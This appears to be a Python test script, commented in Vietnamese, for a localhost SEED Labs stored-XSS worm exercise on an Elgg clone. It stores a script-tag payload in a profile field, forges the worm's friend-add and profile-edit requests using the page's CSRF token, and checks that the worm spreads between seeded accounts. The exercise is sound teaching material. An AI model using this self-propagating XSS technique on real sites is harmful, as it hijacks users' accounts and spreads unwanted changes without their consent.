#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
test_lab.py — Kiểm thử end-to-end cho lab Stored XSS (localhost, dữ liệu giả lập).

Kiểm tra:
    - Đăng nhập, đọc CSRF token do trang nhúng.
    - Lưu payload vào Brief description (đúng giới hạn 250).
    - Trang hồ sơ render payload NGUYÊN VĂN (điều kiện để XSS chạy).
    - Mô phỏng request của worm: kết bạn + đổi About me + tự ghi payload.
    - Lan truyền sang nạn nhân thứ hai.
    - CSRF token sai bị chặn; brief > 250 bị chặn; reset hoạt động.
    - Cú pháp x.js và logic worm (chạy bằng Node với DOM/fetch giả lập).

CÁCH CHẠY:
    python3 lab/test_lab.py
"""

import http.cookiejar
import json
import os
import re
import socket
import subprocess
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

for _stream in (sys.stdout, sys.stderr):
    try:
        _stream.reconfigure(encoding="utf-8")
    except (AttributeError, ValueError):
        pass

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
PY = sys.executable
RESULTS = []
PAYLOAD = "<script src=http://127.0.0.1:8000/x.js></script>"
MSV_ABOUT = "Tài khoản này đã bị Hack bởi 23001927"


def record(name, ok, detail=""):
    RESULTS.append((name, ok))
    print(
        "[%s] %s%s"
        % ("PASS" if ok else "FAIL", name, (" — " + detail) if detail else "")
    )


def free_port():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.bind(("127.0.0.1", 0))
    port = s.getsockname()[1]
    s.close()
    return port


class Browser:
    """Một 'trình duyệt' nhỏ với cookie jar riêng."""

    def __init__(self, base):
        self.base = base
        self.jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(self.jar)
        )

    def request(self, method, path, data=None):
        body = None
        headers = {}
        if data is not None:
            body = urllib.parse.urlencode(data).encode("utf-8")
            headers["Content-Type"] = "application/x-www-form-urlencoded"
        req = urllib.request.Request(
            self.base + path, data=body, headers=headers, method=method
        )
        try:
            with self.opener.open(req, timeout=5) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as exc:
            return exc.code, exc.read().decode("utf-8", "replace")

    def get(self, path):
        return self.request("GET", path)

    def post(self, path, data):
        return self.request("POST", path, data)

    def login(self, username):
        return self.post("/login", {"username": username, "password": "seed"})


def extract_token(body):
    m = re.search(r'"__elgg_token":\s*"([^"]+)"', body)
    return m.group(1) if m else None


def extract_session_username(body):
    m = re.search(r'"user":\s*\{\s*"guid":\s*\d+,\s*"username":\s*"([^"]+)"', body)
    return m.group(1) if m else None


def wait_ready(base):
    for _ in range(80):
        try:
            with urllib.request.urlopen(base + "/healthz", timeout=0.5) as resp:
                if resp.status == 200:
                    return True
        except Exception:
            time.sleep(0.1)
    return False


def run_node_check():
    if not shutil_which("node"):
        record("Cú pháp x.js (node --check)", False, "bỏ qua: không có Node.js")
        return
    r = subprocess.run(
        ["node", "--check", "webroot/x.js"], cwd=ROOT, capture_output=True, text=True
    )
    record("Cú pháp x.js (node --check)", r.returncode == 0, r.stderr.strip()[:160])


def shutil_which(name):
    from shutil import which

    return which(name)


def run_node_worm(body):
    """Chạy x.js trong Node với DOM/fetch giả lập, trả list request đã phát."""
    if not shutil_which("node"):
        return None
    harness = r"""
const calls = [];
global.window = {
  elgg: {
    session: { user: { guid: 42, username: "alice", name: "Alice" } },
    security: { token: { __elgg_token: "TOKEN_ABC", __elgg_ts: 1700000000 } }
  },
  location: { pathname: "/profile/alice", href: "" }
};
global.document = { currentScript: { src: "http://127.0.0.1:8000/x.js" } };
global.fetch = function (url, opts) {
  const params = Object.fromEntries(new URLSearchParams(opts.body));
  calls.push({ url: url, method: opts.method, params: params });
  return Promise.resolve({ ok: true });
};
require("./webroot/x.js");
process.stdout.write(JSON.stringify(calls));
"""
    r = subprocess.run(
        ["node", "-e", harness], cwd=ROOT, capture_output=True, text=True
    )
    if r.returncode != 0:
        return {"error": r.stderr.strip()[:300]}
    return json.loads(r.stdout)


def run_node_worm_guard():
    """Tài khoản attacker (samy) không được tự tấn công chính mình."""
    if not shutil_which("node"):
        return None
    harness = r"""
const calls = [];
global.window = {
  elgg: {
    session: { user: { guid: 41, username: "samy", name: "Samy" } },
    security: { token: { __elgg_token: "T", __elgg_ts: 1 } }
  },
  location: { pathname: "/profile/samy", href: "" }
};
global.document = { currentScript: { src: "http://127.0.0.1:8000/x.js" } };
global.fetch = function (url, opts) { calls.push(url); return Promise.resolve({}); };
require("./webroot/x.js");
process.stdout.write(JSON.stringify(calls));
"""
    r = subprocess.run(
        ["node", "-e", harness], cwd=ROOT, capture_output=True, text=True
    )
    if r.returncode != 0:
        return {"error": r.stderr.strip()[:300]}
    return json.loads(r.stdout)


def main():
    port = free_port()
    base = "http://127.0.0.1:%d" % port
    proc = subprocess.Popen(
        [PY, "lab/app.py", "--port", str(port), "--bind", "127.0.0.1"],
        cwd=ROOT,
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
        text=True,
        encoding="utf-8",
    )
    try:
        if not wait_ready(base):
            print("[FAIL] Ứng dụng lab không khởi động được")
            return 1
        print("=" * 68)
        print("TEST LAB — app chạy tại %s" % base)
        print("=" * 68)

        # 1) Login trang + đăng nhập attacker, lấy token.
        b_samy = Browser(base)
        st, html_login = b_samy.get("/login")
        record(
            "GET /login trả 200",
            st == 200 and "Elgg For SEED Labs" in html_login,
            "status=%s" % st,
        )

        st, html_samy = b_samy.login("samy")
        record(
            "Đăng nhập samy thành công",
            st == 200 and "Samy" in html_samy,
            "status=%s" % st,
        )
        record(
            "Trang nhúng elgg.session.user = samy",
            extract_session_username(html_samy) == "samy",
            extract_session_username(html_samy) or "không thấy",
        )
        token_samy = extract_token(html_samy)
        record(
            "Trang nhúng elgg.security.token",
            bool(token_samy),
            (token_samy or "")[:10] + "...",
        )

        # 2) Attacker lưu payload vào Brief description.
        st, html_samy2 = b_samy.post(
            "/action/profile/edit",
            {
                "briefdescription": PAYLOAD,
                "description": "I love JavaScript, DOM and creative profile pages.",
                "__elgg_token": token_samy,
                "__elgg_ts": "1700000000",
            },
        )
        record("Lưu payload vào Brief của samy", st == 200, "status=%s" % st)
        st, html_samy3 = b_samy.get("/profile/samy")
        record(
            "Brief description render NGUYÊN VĂN (không escape)",
            PAYLOAD in html_samy3 and "&lt;script src=" not in html_samy3,
        )

        # 3) Alice xem hồ sơ samy — mô phỏng đúng các request worm sẽ gửi.
        b_alice = Browser(base)
        st, html_alice = b_alice.login("alice")
        record(
            "Đăng nhập alice thành công",
            st == 200 and extract_session_username(html_alice) == "alice",
        )

        st, search = b_alice.get("/search?q=samy")
        record(
            "Search tìm được samy",
            st == 200 and "Samy" in search and "Boby" not in search,
            "status=%s" % st,
        )
        st, members = b_alice.get("/members")
        record(
            "Trang Members liệt kê đủ 3 tài khoản",
            st == 200 and all(n in members for n in ("Samy", "Alice", "Boby")),
            "status=%s" % st,
        )
        st, no_result = b_alice.get("/search?q=khongco")
        record(
            "Search không có kết quả hiện thông báo",
            st == 200 and "Không tìm thấy" in no_result,
            "status=%s" % st,
        )

        st, viewed = b_alice.get("/profile/samy")
        record(
            "Alice xem profile samy: thấy payload của worm",
            st == 200 and PAYLOAD in viewed,
        )
        token_alice = extract_token(viewed)
        st, _ = b_alice.post(
            "/action/friends/add",
            {
                "friend": "41",
                "__elgg_token": token_alice,
                "__elgg_ts": "1700000000",
            },
        )
        record("Worm: Alice kết bạn với samy (guid 41)", st == 200, "status=%s" % st)
        st, _ = b_alice.post(
            "/action/profile/edit",
            {
                "briefdescription": PAYLOAD,
                "description": MSV_ABOUT,
                "__elgg_token": token_alice,
                "__elgg_ts": "1700000000",
            },
        )
        record("Worm: Alice đổi About me + tự ghi payload", st == 200, "status=%s" % st)

        st, state_raw = b_alice.get("/lab/state")
        state = json.loads(state_raw)
        users = {u["username"]: u for u in state["users"]}
        a = users["alice"]
        record(
            "Alice bị nhiễm: About me đúng nội dung MSV",
            a["about"] == MSV_ABOUT,
            a["about"],
        )
        record("Alice bị nhiễm: Brief chứa lại payload", a["brief"] == PAYLOAD)
        record("Alice đã kết bạn với samy", "samy" in a["friends"], str(a["friends"]))

        # 4) Boby xem hồ sơ Alice đã nhiễm → lan truyền.
        b_boby = Browser(base)
        st, html_boby = b_boby.login("boby")
        record(
            "Đăng nhập boby thành công",
            st == 200 and extract_session_username(html_boby) == "boby",
        )
        st, viewed_boby = b_boby.get("/profile/alice")
        record(
            "Boby xem profile alice: thấy payload (lan truyền)",
            st == 200 and PAYLOAD in viewed_boby,
        )
        token_boby = extract_token(viewed_boby)
        b_boby.post(
            "/action/friends/add",
            {
                "friend": "41",
                "__elgg_token": token_boby,
                "__elgg_ts": "1700000000",
            },
        )
        b_boby.post(
            "/action/profile/edit",
            {
                "briefdescription": PAYLOAD,
                "description": MSV_ABOUT,
                "__elgg_token": token_boby,
                "__elgg_ts": "1700000000",
            },
        )
        st, state_raw = b_boby.get("/lab/state")
        users = {u["username"]: u for u in json.loads(state_raw)["users"]}
        record(
            "Boby bị nhiễm (self-propagation)",
            users["boby"]["about"] == MSV_ABOUT
            and users["boby"]["brief"] == PAYLOAD
            and "samy" in users["boby"]["friends"],
        )

        # 5) CSRF token sai bị chặn.
        st, _ = b_boby.post(
            "/action/profile/edit",
            {
                "briefdescription": "x",
                "description": "y",
                "__elgg_token": "WRONG",
                "__elgg_ts": "1",
            },
        )
        record("CSRF token sai bị chặn (403)", st == 403, "status=%s" % st)

        # 6) Giới hạn 250 ký tự.
        st, _ = b_boby.post(
            "/action/profile/edit",
            {
                "briefdescription": "A" * 251,
                "description": "y",
                "__elgg_token": token_boby,
                "__elgg_ts": "1700000000",
            },
        )
        record("Brief > 250 ký tự bị chặn (413)", st == 413, "status=%s" % st)

        # 7) Độ dài payload thực tế.
        record(
            "Payload link-based <= 250 ký tự",
            len(PAYLOAD) <= 250,
            "%d/250" % len(PAYLOAD),
        )

        # 8) Reset.
        st, _ = b_alice.get("/lab/reset")
        record(
            "Reset đưa về trang đăng nhập",
            st == 200 and "Đăng nhập" in _,
            "status=%s" % st,
        )
        st, state_raw = Browser(base).get("/lab/state")
        users = {u["username"]: u for u in json.loads(state_raw)["users"]}
        record(
            "Reset xoá dấu vết nhiễm",
            users["alice"]["about"] == "Xin chào, tôi là Alice."
            and users["alice"]["brief"] == "Sinh viên năm 3",
        )

        # 9) Node: cú pháp + logic worm.
        run_node_check()
        calls = run_node_worm("")
        if calls is None:
            record("Logic x.js trong Node", False, "bỏ qua: không có Node.js")
        elif isinstance(calls, dict) and "error" in calls:
            record("Logic x.js trong Node", False, calls["error"])
        else:
            ok = len(calls) == 2
            if ok:
                add, edit = calls[0], calls[1]
                ok = (
                    add["url"] == "/action/friends/add"
                    and add["params"].get("friend") == "41"
                    and add["params"].get("__elgg_token") == "TOKEN_ABC"
                    and edit["url"] == "/action/profile/edit"
                    and edit["params"].get("briefdescription") == PAYLOAD
                    and edit["params"].get("description") == MSV_ABOUT
                )
            record(
                "Logic x.js: kết bạn + sửa profile + tự nhân bản",
                ok,
                json.dumps(calls, ensure_ascii=False)[:180] if not ok else "",
            )

        guard = run_node_worm_guard()
        if guard is None:
            record("x.js không tự tấn công attacker", False, "bỏ qua: không có Node.js")
        elif isinstance(guard, dict) and "error" in guard:
            record("x.js không tự tấn công attacker", False, guard["error"])
        else:
            record("x.js không tự tấn công attacker (samy)", guard == [])

    finally:
        proc.terminate()
        try:
            proc.wait(timeout=3)
        except subprocess.TimeoutExpired:
            proc.kill()

    print("=" * 68)
    passed = sum(1 for _n, ok in RESULTS if ok)
    total = len(RESULTS)
    print("TỔNG: %d/%d PASS" % (passed, total))
    failed = [n for n, ok in RESULTS if not ok]
    if failed:
        print("THẤT BẠI: %s" % failed)
    return 0 if passed == total else 1


if __name__ == "__main__":
    raise SystemExit(main())
